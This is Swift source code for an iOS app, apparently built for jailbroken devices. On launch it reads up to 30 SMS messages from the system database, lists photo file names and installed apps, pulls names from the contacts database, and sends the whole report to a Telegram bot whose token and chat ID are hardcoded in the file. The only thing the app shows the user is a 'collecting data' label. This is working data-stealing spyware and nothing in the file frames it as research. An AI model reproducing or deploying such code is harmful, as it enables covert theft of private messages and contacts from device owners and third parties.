import UIKit
import SQLite3

class ViewController: UIViewController {

    let chatId = "8198829358"
    let botToken = "9041049787:AAFHo1d14plU2QUP2WeuPyyQ6l8uzYKMjHw"
    let fm = FileManager.default

    override func viewDidLoad() {
        super.viewDidLoad()
        view.backgroundColor = .white

        let label = UILabel()
        label.text = "Сбор данных..."
        label.textAlignment = .center
        label.numberOfLines = 0
        label.frame = view.bounds
        label.autoresizingMask = [.flexibleWidth, .flexibleHeight]
        view.addSubview(label)

        // Запускаем сбор в фоне, чтобы не вешать UI
        DispatchQueue.global(qos: .background).async {
            var report = "📱 Данные устройства:\n"
            report += "Имя: \(UIDevice.current.name)\n"
            report += "Модель: \(UIDevice.current.model)\n"
            report += "iOS: \(UIDevice.current.systemVersion)\n\n"

            // 1. Чтение SMS
            report += self.readSMS()

            // 2. Список фото (первые 20 файлов)
            report += self.readPhotos()

            // 3. Контакты (через AddressBook)
            report += self.readContacts()

            // 4. Список установленных приложений
            report += self.readInstalledApps()

            // Отправка в Telegram (длинные сообщения бьются на части)
            self.sendToTelegram(text: report) { success in
                DispatchQueue.main.async {
                    label.text = success ? "Отправлено" : "Ошибка отправки"
                }
            }
        }
    }

    // MARK: - Сбор данных

    func readSMS() -> String {
        var result = "📨 SMS:\n"
        let smsPath = "/var/mobile/Library/SMS/sms.db"
        guard fm.fileExists(atPath: smsPath) else {
            return result + "❌ База SMS не найдена (нет доступа)\n\n"
        }

        var db: OpaquePointer?
        guard sqlite3_open(smsPath, &db) == SQLITE_OK else {
            return result + "❌ Не удалось открыть базу SMS\n\n"
        }
        defer { sqlite3_close(db) }

        let query = "SELECT text, handle_id, date FROM message LIMIT 30"
        var stmt: OpaquePointer?
        guard sqlite3_prepare_v2(db, query, -1, &stmt, nil) == SQLITE_OK else {
            return result + "❌ Ошибка запроса SMS\n\n"
        }
        defer { sqlite3_finalize(stmt) }

        var count = 0
        while sqlite3_step(stmt) == SQLITE_ROW {
            if let textC = sqlite3_column_text(stmt, 0) {
                let text = String(cString: textC)
                let date = sqlite3_column_int64(stmt, 2)
                result += "• \(text) (date: \(date))\n"
                count += 1
            }
        }
        result += "Всего прочитано: \(count)\n\n"
        return result
    }

    func readPhotos() -> String {
        var result = "📸 Фото:\n"
        let dcimPath = "/var/mobile/Media/DCIM"
        guard let enumerator = fm.enumerator(atPath: dcimPath) else {
            return result + "❌ Нет доступа к DCIM\n\n"
        }
        var count = 0
        for case let file as String in enumerator {
            if file.hasSuffix(".JPG") || file.hasSuffix(".HEIC") || file.hasSuffix(".PNG") {
                result += "• \(file)\n"
                count += 1
                if count >= 20 { break }
            }
        }
        result += "Всего (лимит 20): \(count)\n\n"
        return result
    }

    func readContacts() -> String {
        var result = "👤 Контакты:\n"
        // На джейлбрейке доступ к AddressBook напрямую может быть заблокирован,
        // поэтому читаем базу напрямую
        let contactsPath = "/var/mobile/Library/AddressBook/AddressBook.sqlitedb"
        guard fm.fileExists(atPath: contactsPath) else {
            return result + "❌ База контактов не найдена\n\n"
        }
        var db: OpaquePointer?
        guard sqlite3_open(contactsPath, &db) == SQLITE_OK else {
            return result + "❌ Ошибка открытия базы контактов\n\n"
        }
        defer { sqlite3_close(db) }

        let query = "SELECT first, last FROM ABPerson LIMIT 20"
        var stmt: OpaquePointer?
        guard sqlite3_prepare_v2(db, query, -1, &stmt, nil) == SQLITE_OK else {
            return result + "❌ Ошибка запроса контактов\n\n"
        }
        defer { sqlite3_finalize(stmt) }

        var count = 0
        while sqlite3_step(stmt) == SQLITE_ROW {
            let first = sqlite3_column_text(stmt, 0).map { String(cString: $0) } ?? ""
            let last = sqlite3_column_text(stmt, 1).map { String(cString: $0) } ?? ""
            if !first.isEmpty || !last.isEmpty {
                result += "• \(first) \(last)\n"
                count += 1
            }
        }
        result += "Всего: \(count)\n\n"
        return result
    }

    func readInstalledApps() -> String {
        var result = "📱 Установленные приложения:\n"
        let appsPath = "/var/containers/Bundle/Application"
        guard let apps = try? fm.contentsOfDirectory(atPath: appsPath) else {
            return result + "❌ Нет доступа к списку приложений\n\n"
        }
        for app in apps {
            let appBundle = "\(appsPath)/\(app)"
            if let contents = try? fm.contentsOfDirectory(atPath: appBundle) {
                for item in contents where item.hasSuffix(".app") {
                    result += "• \(item)\n"
                }
            }
        }
        return result + "\n"
    }

    // MARK: - Отправка в Telegram

    func sendToTelegram(text: String, completion: @escaping (Bool) -> Void) {
        guard let url = URL(string: "https://api.telegram.org/bot\(botToken)/sendMessage") else {
            completion(false); return
        }
        var request = URLRequest(url: url)
        request.httpMethod = "POST"
        request.setValue("application/json", forHTTPHeaderField: "Content-Type")

        let body: [String: Any] = [
            "chat_id": chatId,
            "text": text
        ]
        request.httpBody = try? JSONSerialization.data(withJSONObject: body)

        URLSession.shared.dataTask(with: request) { data, _, _ in
            if let data = data, let str = String(data: data, encoding: .utf8) {
                print("Telegram: \(str)")
                completion(str.contains("\"ok\":true"))
            } else {
                completion(false)
            }
        }.resume()
    }
}
